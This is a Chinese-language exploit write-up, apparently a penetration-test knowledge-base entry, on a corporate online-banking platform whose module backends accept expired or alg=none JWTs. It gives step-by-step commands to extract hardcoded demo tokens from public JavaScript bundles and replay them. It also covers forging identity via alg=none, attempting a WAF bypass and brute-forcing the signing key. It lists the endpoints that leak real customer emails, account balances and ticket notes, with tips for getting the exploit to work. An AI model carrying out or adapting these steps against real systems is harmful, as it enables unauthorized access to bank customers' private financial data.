# OBE 模块 BFF 不校验 JWT exp（按模块分裂）—— 过期演示令牌重放

> **勘误 1（2026-11-11，依据 finding_id=947 / kb id=1197）**：本文第 6 步「alg=none 一律被拦、不可伪造身份」的边界结论**不成立**。在 `bff-obe-acuerdo-cuenta-corriente` 模块 BFF 上，`{"alg":"none","typ":"JWT"}` + 空签名返回 200，返回同一组真实账户，即签名不校验、身份可伪造。第 6 步表格保留为「原模块上的历史观测」。详见 kb `obe-cuenta-corriente-bff-jwt-alg-none-identity-forgery`（id=1197）。
>
> **勘误 2（2026-11-11，依据 finding_id=949）**：本文原结论「`/obe/modulos/<modulo>/api/v1.0/*` 的 BFF 均不校验 exp」**过度概括**。实测按模块分裂：`reclamos-ayuda`、`bff-obe-acuerdo-cuenta-corriente` 接受过期令牌；`bandeja-aprobaciones`、`prestamos-consultas-v2`、`menu` 以及网关 `/obe/api/*` **正确返回 401 JWT expired**。复现时必须逐模块验证，不能外推。

## 结论（一句话）
OBE 模块 BFF 对 JWT `exp` 的校验实现不一致：`reclamos-ayuda` 与 `bff-obe-acuerdo-cuenta-corriente` 只验 HS256 签名、不校验 exp，公开 SPA bundle 里硬编码的三枚演示账号 JWT（exp 分别 2023-11-29 / 2024-02-20 / 2024-09-20）匿名重放即可读真实企业工单（含内部处理备注）与企业客户 PII；同 host 的 bandeja-aprobaciones / prestamos-consultas-v2 / menu / `/obe/api/*`（jjwt）均正常拒绝过期令牌。

## 前置条件
- 目标为企业网银 OBE 系（SPA 在 `/obe/`，模块 API 在 `/obe/modulos/<modulo>/api/v1.0/`）。
- 能匿名拉取 `/obe/` 及其 JS chunk（无需任何账号/会话）。
- 本机直连：`curl --noproxy '*'` / `requests.Session().trust_env=False`。挂代理会拿到代理页造成假 200/假 401。
- 限速 ≥2.5s/请求；全程只 GET。

## 第 1 步：从公开 bundle 取演示 JWT（不要凭记忆硬编）
```bash
BASE=https://<HOST>
curl -sS --noproxy '*' "$BASE/obe/" -o obe.html
grep -oE 'src="[^"]+\.js"' obe.html
# 逐层跟进 main.*.js 与懒加载 chunk（reclamos-ayuda / bff-obe-acuerdo-cuenta-corriente /
# prestamos-consultas-v2 等），在 JS 里搜演示令牌前缀：
for js in $(grep -oE '/obe/[^"]+\.js' obe.html); do
  curl -sS --noproxy '*' "$BASE$js" | grep -oE 'eyJhbGciOiJIUzI1NiJ9\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+'
done | sort -u
```
实测令牌分布（同一 host，三枚均已过期）：
- `/obe/modulos/reclamos-ayuda/141.js` → usuario `test0506`，exp=1708456444（2024-02-20），cuitEmpresaSeleccionada 为某企业 CUIT
- `/obe/modulos/bff-obe-acuerdo-cuenta-corriente/414.js` → usuario `andrusaba`，exp=1726796789（2024-09-20）
- `/obe/modulos/prestamos-consultas-v2/378.js` → usuario `dgutierrez`，exp=1701287252（2023-11-29）

解 payload 看身份与 exp（过期与否不影响利用）：
```python
import base64, json
p = "<payload>"
p += "=" * (-len(p) % 4)
print(json.loads(base64.urlsafe_b64decode(p)))   # usuario / cuitEmpresaSeleccionada / exp
```

## 第 2 步：基线（证明端点需要令牌）
```http
GET /obe/modulos/reclamos-ayuda/api/v1.0/reclamos HTTP/1.1
Host: <HOST>
Accept: application/json, text/plain, */*
Referer: https://<HOST>/obe/
```
实测：`HTTP/1.1 401 Unauthorized`，Content-Length: 0。

## 第 3 步：重放过期令牌（核心 PoC）
```bash
JWT='<DEMO_JWT_FROM_BUNDLE>'   # exp 已过期数年
curl -sS --noproxy '*' -i \
  -H "Authorization: Bearer $JWT" \
  -H 'Accept: application/json, text/plain, */*' \
  -H "Referer: https://<HOST>/obe/" \
  "https://<HOST>/obe/modulos/reclamos-ayuda/api/v1.0/reclamos"
```
判据：`200 OK` + JSON。实测回显 5586B，`solicitudes` 共 15 条，字段含
`numero_ticket`（如 R14720366…R1506822）/ `creacion`（如 2026-10-08T17:21:16+00:00）/ `motivo` / `estado` / `nota_cliente`（内部处理备注）。
- `test0506` → 200/5586B，15 条真实工单
- `andrusaba` → 200/5586B，与上者逐字节相同（同一企业主体）
- `dgutierrez` → 200/18B `{"solicitudes":[]}`（该演示身份名下无工单，仍证明 exp 未被拒）

## 第 4 步：acuerdo BFF 的企业 PII 面
```http
GET /obe/modulos/bff-obe-acuerdo-cuenta-corriente/api/v1.0/GetCorreoElectronicoCliente HTTP/1.1
Host: <HOST>
Authorization: Bearer <DEMO_JWT>
```
实测（无 token → 401；三枚过期 token 均 200）：
- `GetCorreoElectronicoCliente` → `{"respuesta":"<REDACTED_EMAIL>"}`，三枚 token 各回不同真实邮箱
- `GetIdPersona/1` → `9245278` / `14127599` / `12052390`（不同 id_persona）
- `ObtenerEjecutivoAsignado` → 200 返回客户经理姓名/邮箱（某枚为 RAUL ARMELI），或 422 `CLIENTE_SIN_EJECUTIVO_ASIGNADO`（业务层响应，证明已过鉴权）
- `GetListadoCuentasVista` → 企业活期账户数组：`identificador_unificado` / `fecha_alta` / `saldo` / `estado` / `tipo` / `clase` / 24 位 `id_cuenta_vista`（内含分支-账户-Bantotal 映射）

同一枚令牌换另一演示 usuario → 只回其名下数据，说明身份语义仍按 claims 生效。

## 第 5 步：模块级对照矩阵（本条最关键判据，别外推）
同一枚过期令牌（test0506 / andrusaba / dgutierrez）逐个模块打：

| 模块 / 端点 | 无 token | 带过期 token | 结论 |
|---|---|---|---|
| `reclamos-ayuda` `/api/v1.0/reclamos` | 401/0B | **200/5586B，15 条工单** | 未校验 exp |
| `bff-obe-acuerdo-cuenta-corriente` `GetCorreoElectronicoCliente` / `GetIdPersona/1` / `ObtenerEjecutivoAsignado` / `GetListadoCuentasVista` | 401 | **200，真实邮箱/id_persona/客户经理/账户余额** | 未校验 exp |
| `bandeja-aprobaciones` 6 个读端点 | 400/0B | 401/0B | 正确拒绝 |
| `prestamos-consultas-v2` 2 个读端点 | 400/0B | 401/0B | 正确拒绝 |
| `menu` `/api/nav-items/v1.0` | — | 401 `Unauthorized access: JWT expired 85890920807 milliseconds ago at 2024-02-20T19:14:04.000Z. Current time: ... Allowed clock skew: 0 milliseconds.` | 正确拒绝 |
| 网关 `/obe/api/llaveEnMano/...` | — | 401 `Token invalido o vencido. JWT expired at ...` | 正确拒绝 |

→ 结论：不是通知接口孤例，也不是 OBE BFF 全局缺陷，而是**按模块实现不一致**；未修模块的过期演示令牌重放即构成未授权数据读取面。

## 第 6 步：原模块上的伪造面观测（历史结果，已被勘误 1 部分推翻）
| 变异 | 结果 |
|---|---|
| 仅改 payload 的 `usuario` / `exp`，保留原签名 | 401（body "401"） |
| 改 header（含 `{"alg":"HS256","typ":"JWT"}`） | 401 |
| 空签名 / 随机签名 | 401 |
| 字面 `alg=none` | F5 ASM 拦截页（约 9819B） |
| Unicode 转义头 `{"alg":"non\u0065"}` 绕 F5 | 落到应用层，仍 401 |
| HS256 密钥离线字典 10,997 候选 | 零命中 |
| 5.6MB 公开 bundle 搜 secret/hmac/clave/signing | 无密钥字面量 |

原结论（**已修正**）：~~只能重放既有演示身份，不能提权到任意 usuario~~。
现状：`acuerdo-cuenta-corriente` 模块 BFF 接受 alg=none + 空签名（200，同组真实账户）→ **身份可伪造**，见 kb id=1197；其余模块是否同样宽松需逐个复测。

## 失败/误判排查
1. 所有请求都 200 且 body 是 HTML → 走了代理，改 `--noproxy '*'`。
2. 401 + `WWW-Authenticate` 提 issuer/invalid signature → 拿了别的组件（如 OBI 系 RS256 authMock）的令牌，回本 host `/obe/` bundle 重新取。
3. 200 但 `{"solicitudes":[]}` → 该演示 usuario 名下确无工单，换高权限演示 usuario 或换账户面模块，不要据此否定 exp 缺失。
4. 改 payload 就 401 → 正常（签名层有效），不要因此否定 exp 缺失；判据是「同一枚未篡改过期令牌 200 vs 无令牌 401」。
5. 某模块带过期 token 返回 401 → 该模块已补 exp 校验，属正常；本漏洞的形态就是模块间不一致。
6. alg=none 遇到 9819B HTML → F5 ASM 拦截页，不是应用拒绝；换 `--http1.1` + 浏览器 UA 复测。
7. 24 小时内复测若 reclamos/acuerdo 也 401 → 可能已下线演示令牌或补了 exp 校验，按证伪处理。

## 证伪条件
- 用 bundle 内过期令牌复测 `reclamos` / acuerdo PII 端点返回 401；或
- 无 Authorization 也返回同样 200 数据（说明不是令牌授权，是另一类未授权）；或
- 目标所有模块均拒绝过期令牌（说明已修复，本条限定为「部分模块 exp 不校验」）。